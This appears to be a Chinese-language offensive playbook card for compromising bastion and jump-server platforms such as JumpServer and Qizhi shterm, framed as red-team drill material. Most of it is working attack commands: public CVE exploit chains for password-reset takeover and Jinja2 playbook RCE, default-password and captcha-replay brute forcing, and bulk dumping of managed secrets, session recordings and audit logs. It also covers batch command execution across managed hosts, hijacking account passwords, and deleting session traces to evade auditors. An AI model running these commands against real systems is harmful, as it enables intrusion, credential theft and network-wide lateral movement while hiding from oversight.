---
name: bastion-jumpserver
aliases: ["2222端口是堡垒机", "齐治堡垒机怎么过认证", "堡垒机里托管了多少机器", "行云管家页面暴露了"]
description: >-
  堡垒机 / 运维跳板登录页暴露时用。触发：JumpServer（页面出现 `Core`/`KoKo`/`Luna`、端口 2222/22222）、齐治 shterm（`/shterm/`）、
  行云管家（`/cloudbox/`）、帕拉迪 PAD（`8443`）；页面或 JS 里出现 `JumpServer`、`Shterm`、`堡垒机`、`运维安全`、`4A`；
  `/api/v1/authentication/auth/` 有回包、响应头带 `X-JMS-ORG`。
  产出：产品+版本 → 过认证 → 资产清单与托管凭据 → 批量执行落点（四档：bastion-fingerprint / bastion-auth-bypass / bastion-asset-dump / false-positive）。
group: nonweb
chain_stage: ③ 边界突破·运维入口
absorbed:
  - jumpserver-attack（v2/v3 API 面、KoKo/Lion 组件、Celery/Ansible 任务面）
  - bastion-default-cred（齐治 / 行云 / 帕拉迪 / 安恒 默认口令与验证码面）
  - cve-kit：CVE-2023-42820 / CVE-2024-29201 / CVE-2024-29202
version: 1.0.0
---

# 堡垒机与运维跳板（JumpServer / 齐治 / 行云管家 / 帕拉迪）

## 一、触发信号
- 页面特征：标题或页脚出现 `JumpServer`、`Core`、`KoKo`、`Luna`、`Shterm`、`堡垒机`、`运维安全网关`、`4A`、`安全运维`；一级菜单是"资产 / 账号 / 会话 / 审计"四件套。
- 路径特征：`/core/auth/login/`、`/api/v1/authentication/auth/`、`/static/js/`（JumpServer）；`/shterm/`、`/audit/`、`/login.php`（齐治）；`/cloudbox/`、`/cloudbox/login`（行云管家）；`/#/login` + `pad` 字样（帕拉迪）。
- 端口特征：`2222` / `22222`（KoKo SSH）、`8080`（Core）、`8081`（Lion）、`5000`（KoKo HTTP/WS）、`443`/`8443`（Web 门户）。
- 头与 Cookie 特征：`X-JMS-ORG`、`jms_org`、`SESSION_COOKIE`、`csrftoken` 同时出现（Django + JumpServer 全家桶）；`Server` 是 `nginx`/`openresty` 而页面是 Django 风格表单。
- 环境信号：孤立的"能登全网主机"门户；主机名带 `jump`、`bastion`、`jms`、`ops`、`shterm`；域内用户抱怨"要先进堡垒机才能上机器"。

## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `bastion-asset-dump` | 登录后取到真数据：资产 IP ≥5 条、托管账号（明文 secret 或一键登录成功）、会话录像文件、批量执行有回显 | 能指着一条账号说清它管哪台机，或批量执行在目标机上有 `uid=` 级回显 |
| `bastion-auth-bypass` | 绕认证/口令命中并**实测进到登录后页面**（有资产树或用户菜单） | 带会话的请求回 200 且 body 含 `assets`/`users`/`count` 结构，不接受登录页 302 |
| `bastion-fingerprint` | 产品与版本钉住（`/api/health/`、静态资源版本号、登录页版本串），未进后台 | 版本来自产品自述，不从"看起来像"推 |
| `false-positive` | 登录页是反代/蜜罐默认页；`/api/v1/...` 全 404 只剩一张静态 HTML；版本对但所有接口 401 且无绕过面 | 三处证据互相矛盾即判假 |

硬门槛：账号类成果一律以"能登录并读到登录后数据"为准——只有凭据不算。托管凭据必须 API 取到明文 secret 且在目标机上验证通过，或走一键登录/批量执行拿到回显。版本必须自述来源（`/api/health/`、`/api/v1/settings/public/`、静态资源 hash），不靠 favicon 猜。

## 三、命令

### 3.1 指纹与版本定位（先钉版本，再决定打哪条历史链）
```bash
curl -sk https://<TARGET>/api/health/ | head -c 200                        # {"status":0,...} = Core 活着
curl -sk "https://<TARGET>/api/v1/settings/public/?_=$(date +%s)" | jq . | head -20
curl -sk https://<TARGET>/core/auth/login/ | grep -oE 'v[0-9]+\.[0-9]+\.[0-9]+|static/js/[^"]{8,60}' | head
curl -skI https://<TARGET>/core/auth/login/ | grep -Ei 'server|x-jms|set-cookie|content-type'
# 端点存在性（回 401/400 就有打的价值；全 404 基本是假站或换了前缀）
for p in /api/v1/authentication/auth/ /api/v1/authentication/login/ /api/v1/assets/ \
         /api/v1/accounts/accounts/ /api/v1/terminal/sessions/ /api/v1/ops/jobs/; do
  printf '%s %s\n' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 6 "https://<TARGET>$p")" "$p"
done
# 齐治 / 行云 / 帕拉迪 / 通用运维门户（SPA 全路径回 200，必须看 body 里的关键词）
for p in /shterm/ /shterm/login /audit/ /cloudbox/ /cloudbox/login /login; do
  printf '%s %-18s %s\n' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 6 "https://<TARGET>$p")" "$p" \
    "$(curl -sk --max-time 6 "https://<TARGET>$p" | grep -oiE 'shterm|行云|cloudbox|帕拉迪|堡垒机|JumpServer' | head -1)"
done
nmap -Pn -sV -p2222,22222,8080,8081,5000,443,8443 --script=banner <TARGET>   # KoKo 的 SSH banner 自报版本
```

### 3.2 JumpServer 历史链（按版本区间选一条，逐条验到回显为止）
```bash
# CVE-2023-42820：忘记密码的验证码可重放/可预测 → 重置任意账号（影响 v2.x–v3.6.x，v3.6.5 修复）
curl -sk -X POST https://<TARGET>/api/v1/authentication/password/reset-code/ \
  -H 'Content-Type: application/json' -d '{"email":"<USER>@corp.local"}'      # 200 + 已发送 = 面在
python3 CVE-2023-42820.py -u https://<TARGET> -u <USER>                      # 公开 PoC：预测/复用 reset token
curl -sk -X POST https://<TARGET>/api/v1/authentication/password/reset/ \
  -H 'Content-Type: application/json' -d '{"token":"<TOKEN>","password":"<NEWPASS>"}'   # 200 = 已改密
# CVE-2024-29201：低权号绕过会话连接限制（Koko），连本不该连的资产（影响 ≤3.10.6，3.10.7 修复）
curl -sk -X POST "https://<TARGET>/api/v1/terminal/tasks/" -H "Authorization: Bearer <LOWPRIV_TOKEN>" \
  -H 'Content-Type: application/json' -d '{"type":"connect","asset":"<ASSET_ID>","account":"<ACC_ID>"}'   # 200 + 返回 koko 地址 = 绕过
# CVE-2024-29202：Ansible/Celery 作业里的 Jinja2 模板注入 → 作业执行端 RCE
PB=$(curl -sk -X POST https://<TARGET>/api/v1/ops/playbooks/ -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' \
  -d '{"name":"p1","content":"- hosts: localhost\n  tasks:\n  - debug: msg={{ lookup(\"pipe\",\"id\") }}"}' | jq -r .id)
JOB=$(curl -sk -X POST https://<TARGET>/api/v1/ops/jobs/ -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d "{\"name\":\"j1\",\"type\":\"adhoc\",\"playbook\":\"$PB\"}" | jq -r .id)
curl -sk -X POST "https://<TARGET>/api/v1/ops/jobs/$JOB/execution/" -H "Authorization: Bearer <TOKEN>"
EXEC=$(curl -sk "https://<TARGET>/api/v1/ops/job-executions/?job=$JOB" -H "Authorization: Bearer <TOKEN>" | jq -r '.results[0].id')
curl -sk "https://<TARGET>/api/v1/ops/job-executions/$EXEC/log/" -H "Authorization: Bearer <TOKEN>" | grep -E 'uid=|root'
# 未授权信息面 + 默认口令（先拿版本与账号面，再决定要不要打字典，别一上来就锁号）
curl -sk "https://<TARGET>/api/v1/authentication/login/?token=x" | head -c 300
curl -sk -X POST https://<TARGET>/api/v1/authentication/auth/ \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"admin"}'
curl -sk -X POST https://<TARGET>/api/v1/authentication/auth/ \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"admin@123"}'
```

### 3.3 通用面：默认口令 / 验证码可重放 / 找回逻辑 / SSO 绑定
```bash
# 默认口令矩阵：每档只打一次，命中就停（堡垒机自己有锁定与告警）
for c in 'admin:admin' 'admin:admin@123' 'admin:Admin@123' 'admin:JumpServer@123' 'shterm:shtadmin' 'admin:123456'; do
  u=${c%%:*}; p=${c#*:}
  echo "$(curl -sk -o /dev/null -w '%{http_code}' -X POST https://<TARGET>/api/v1/authentication/auth/ \
    -H 'Content-Type: application/json' -d "{\"username\":\"$u\",\"password\":\"$p\"}") $c"
done
# 验证码：取一次 key 反复用（key 可重放时图形码这道闸等于没有）
curl -sk "https://<TARGET>/api/v1/authentication/captcha/" | jq -r '.key'      # 记下 <KEY>
for p in $(head -50 pass.txt); do
  curl -sk -X POST https://<TARGET>/api/v1/authentication/auth/ -H 'Content-Type: application/json' \
    -d "{\"username\":\"<USER>\",\"password\":\"$p\",\"captcha\":\"<CAPTCHA>\",\"captcha_key\":\"<KEY>\"}" \
    | grep -q '"token"' && { echo "HIT $p"; break; }
done
# 找回密码当 oracle：存在/不存在账号回包与耗时不同 → 拿账号表（完整打法在 auth-oracle-enum）
curl -sk -X POST https://<TARGET>/api/v1/authentication/password/reset-code/ \
  -H 'Content-Type: application/json' -d '{"email":"nobody@corp.local"}' -w ' [%{time_total}s]\n'
# SSO 绑定：看启用了哪套（LDAP/OIDC/SAML/CAS），能否用自建 IdP 断言把自己绑成管理员
curl -sk https://<TARGET>/api/v1/settings/public/ | grep -Eo 'AUTH_[A-Z_]+|LOGIN_[A-Z_]+|SSO[A-Z_]*' | sort -u
```

### 3.4 进去之后（堡垒机的价值在这里：资产 + 凭据 + 录像 + 审计）
```bash
# 资产清单：全部主机 IP / 平台 / 组织（v3 用 assets/assets，v2 用 assets/hosts）
curl -sk "https://<TARGET>/api/v1/assets/hosts/?limit=200" -H "Authorization: Bearer <TOKEN>" \
  | jq -r '.results[]? | "\(.name)\t\(.address)\t\(.platform)"' | head -50
curl -sk "https://<TARGET>/api/v1/assets/assets/?limit=200" -H "Authorization: Bearer <TOKEN>" | jq '.count'
# 托管账号：能取 secret 等于拿到全网账号；privileged=true 的先看
curl -sk "https://<TARGET>/api/v1/accounts/accounts/?limit=200" -H "Authorization: Bearer <TOKEN>" \
  | jq -r '.results[]? | "\(.username)\t\(.asset.name)\t\(.privileged)\t\(.secret_type)"'
curl -sk "https://<TARGET>/api/v1/accounts/accounts/<ACC_ID>/secret/" -H "Authorization: Bearer <TOKEN>"
# 会话录像与命令审计（历史口令、历史命令全在里面，常比资产表更值钱）
curl -sk "https://<TARGET>/api/v1/terminal/sessions/?limit=50" -H "Authorization: Bearer <TOKEN>" | jq '.count'
curl -sk -o s1.replay "https://<TARGET>/api/v1/terminal/sessions/<SID>/replay/?type=guacamole" -H "Authorization: Bearer <TOKEN>"
curl -sk "https://<TARGET>/api/v1/audits/commands/?limit=100" -H "Authorization: Bearer <TOKEN>" | jq -r '.results[]?|.input' | head -50
curl -sk "https://<TARGET>/api/v1/audits/login-logs/?limit=100" -H "Authorization: Bearer <TOKEN>" | jq '.count'
# 一次拉全量落盘（报告直接用，别手抄）；每类一个 jsonl + 行数
for e in assets/hosts accounts/accounts terminal/sessions audits/commands audits/login-logs; do
  o="jms-$(echo "$e" | tr / -).jsonl"
  curl -sk "https://<TARGET>/api/v1/$e/?limit=500" -H "Authorization: Bearer <TOKEN>" | jq -c '.results[]?' > "$o"
  printf '%s %s\n' "$(wc -l < "$o")" "$o"
done
```

### 3.5 落执行：批量命令与 Web CLI（堡垒机能登的全网 = 一条命令打全网）
```bash
# 作业/批量执行：用已有高权托管账号对一批资产跑命令
curl -sk -X POST "https://<TARGET>/api/v1/ops/adhoc/" -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' \
  -d '{"name":"chk","type":"shell","assets":["<ASSET_ID>"],"accounts":["<ACC_ID>"],"command":"id; hostname; uname -a"}'
curl -sk -X POST "https://<TARGET>/api/v1/ops/adhoc/<ADHOC_ID>/execution/" -H "Authorization: Bearer <TOKEN>"
curl -sk "https://<TARGET>/api/v1/ops/job-executions/<EXEC_ID>/log/" -H "Authorization: Bearer <TOKEN>" | tail -40
# Web CLI / Luna：拿到组件与连接地址后直接开交互 shell
curl -sk "https://<TARGET>/api/v1/terminal/terminal-components/" -H "Authorization: Bearer <TOKEN>" | jq
curl -sk -X POST "https://<TARGET>/api/v1/terminal/tasks/" -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"type":"connect","asset":"<ASSET_ID>","account":"<ACC_ID>"}' \
  | jq -r '.url,.terminal'                                        # 回 ws:// / tcp 地址 = 可直连
ssh -p 2222 <ACCOUNT>@<TARGET>                                    # KoKo 端口直连（口令取托管凭据那把）
```

### 3.6 取凭据与改密：把跳板账号变成我们的（拿到就验，不验不算）
```bash
# 导出连接串/账号表
curl -sk "https://<TARGET>/api/v1/accounts/accounts/?limit=500" -H "Authorization: Bearer <TOKEN>" \
  | jq -r '.results[]? | "\(.username)@\(.asset.address)\t\(.secret_type)"' > conn.txt
# 改密：把可控托管账号的密码换成我们的，再让堡垒机自己验一遍
curl -sk -X PATCH "https://<TARGET>/api/v1/accounts/accounts/<ACC_ID>/" -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"secret":"<NEWPASS>"}'
curl -sk -X POST "https://<TARGET>/api/v1/accounts/accounts/<ACC_ID>/verify/" -H "Authorization: Bearer <TOKEN>"
# 实测：用新口令直连被管主机，回到 shell prompt 才算 bastion-asset-dump
ssh <ACCOUNT>@<ASSET_IP> -o PreferredAuthentications=password
```

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 资产 IP 清单（≥5 台） | 跳过资产发现，直接按清单打 | `postexp/internal-pivot-scan`、`priority-triage` |
| 托管凭据（明文 secret / 一键登录） | 直连被管主机 → 提权 / 横向 | `postexp/lateral-movement`、`postexp/host-credential-harvest` |
| 批量执行回显（`uid=0`） | 全网铺面 + 落驻留 | `postexp/internal-pivot-scan`、`windows-persistence`/`linux-persistence` |
| 会话录像 / 命令审计 | 提历史口令、运维习惯、内部域名与网段 | `postexp/host-credential-harvest`、`osint-people-mail` |
| 堡垒机自身 shell（RCE 链成） | 主机上翻 `config.yml`（DB 口令、`SECRET_KEY`、许可证） | 本卡 §3.6 + `postexp/host-credential-harvest` |
| 只有版本与指纹，打不动 | 按版本找对应 CVE，或转默认口令矩阵 | 本卡 §3.2、`nonweb/network-security-device` |

## 五、常见假阴性（这几条最容易判成"堡垒机打不动"）
1. **版本对但补丁已打**：`/api/health/` 与静态资源版本号都落在受影响区间，但厂商只回改后端、不升版本号（JumpServer 常见）；判据必须落到利用回显，不能凭版本号下结论。
2. **默认口令被改但 API 仍泄露版本**：`auth/auth/` 回 401 不等于没面；`/api/v1/settings/public/`、`/api/health/`、`/core/auth/login/` 常仍无鉴权回版本，先钉版本再换打法。
3. **只能登进去看不到资产（RBAC）**：低权号 `/api/v1/assets/` 回 `count: 0` 或 403，是组织/角色隔离；带 `X-JMS-ORG: <org_id>` 重取，或查 `/api/v1/perms/users/` 看有没有别的组织。
4. **托管凭据需要二次审批**：`secret/` 回 403 且提示"需要审批"，记成"凭据存在但取不到明文"；改走批量执行（用托管账号跑命令，不需要看密码）或从会话录像里翻历史输入的口令。
5. **验证码看着不可重放**：单个 `captcha_key` 用一次就失效，但接口在会话级仍允许多次尝试；用 `curl -c jar -b jar` 保会话再打，比无会话快得多。
6. **只测 Web 面漏了 KoKo 的 2222**：`ssh -p 2222` 的 banner 直接暴露版本与 `KoKo`，且有独立认证面（可能允许口令直登被管机）；Web 打不动时先摸 `2222`/`5000`。
7. **404 不等于不是堡垒机**：SPA 型门户（行云、帕拉迪）所有子路径都回同一张 200 HTML；必须看 JS bundle 里的 API 前缀（`/api/v1/`、`/cloudbox/api/`）才能找到真接口。

## 六、清理与留痕
- 改过密的托管账号逐个复原：`PATCH accounts/accounts/<ACC_ID>/ {"secret":"<ORIGINAL>"}` + `verify/` 复核；不还原等于给客户留一个打不开的账号。
- 我们建的作业全删：`DELETE /api/v1/ops/playbooks/<ID>/`、`DELETE /api/v1/ops/jobs/<ID>/`、`DELETE /api/v1/ops/adhoc/<ID>/`；注意删记录不等于删执行日志，`job-executions` 里的痕迹要单独核。
- 会话处置：`DELETE /api/v1/terminal/sessions/<SID>/` 清掉我们自己建的会话，否则审计员一眼看到异常源 IP 与非常规时段。
- 本地证据（`*.replay`、导出的 jsonl、`conn.txt`）只放演练机私有目录（`chmod 700`）；口令脱敏进报告，原件只在案卷。
- 留痕写 `runs/bastion-<target>.md`：产品+版本、命中的链（CVE / 默认口令 / 逻辑绕过）、取数条数（资产 N 台、账号 N 个、会话 N 条）、批量执行回显原文。

## 七、与相邻卡的分工
本卡只打"运维入口"：认产品与版本 → 过认证 → 取资产/凭据/审计 → 用堡垒机自己的批量执行落命令。网络边界设备（VPN / 防火墙 / 负载均衡）的指纹→CVE→配置原文在 `nonweb/vpn-edge-appliance`；堡垒机作为"安全设备"的默认口令矩阵、设备侧配置取证与 SNMP 面在 `nonweb/network-security-device`，两卡共用入口表但入口之后归本卡；取到资产清单与托管凭据后打下一台交 `postexp/lateral-movement`，主机内凭据再收割交 `postexp/host-credential-harvest`；忘记密码/验证码这一类通用认证逻辑的完整打法在 `auth/password-reset-ato` 与 `auth/auth-oracle-enum`，本卡只借其中堡垒机特有的"验证码重放"与"SSO 绑定绕过"两段。
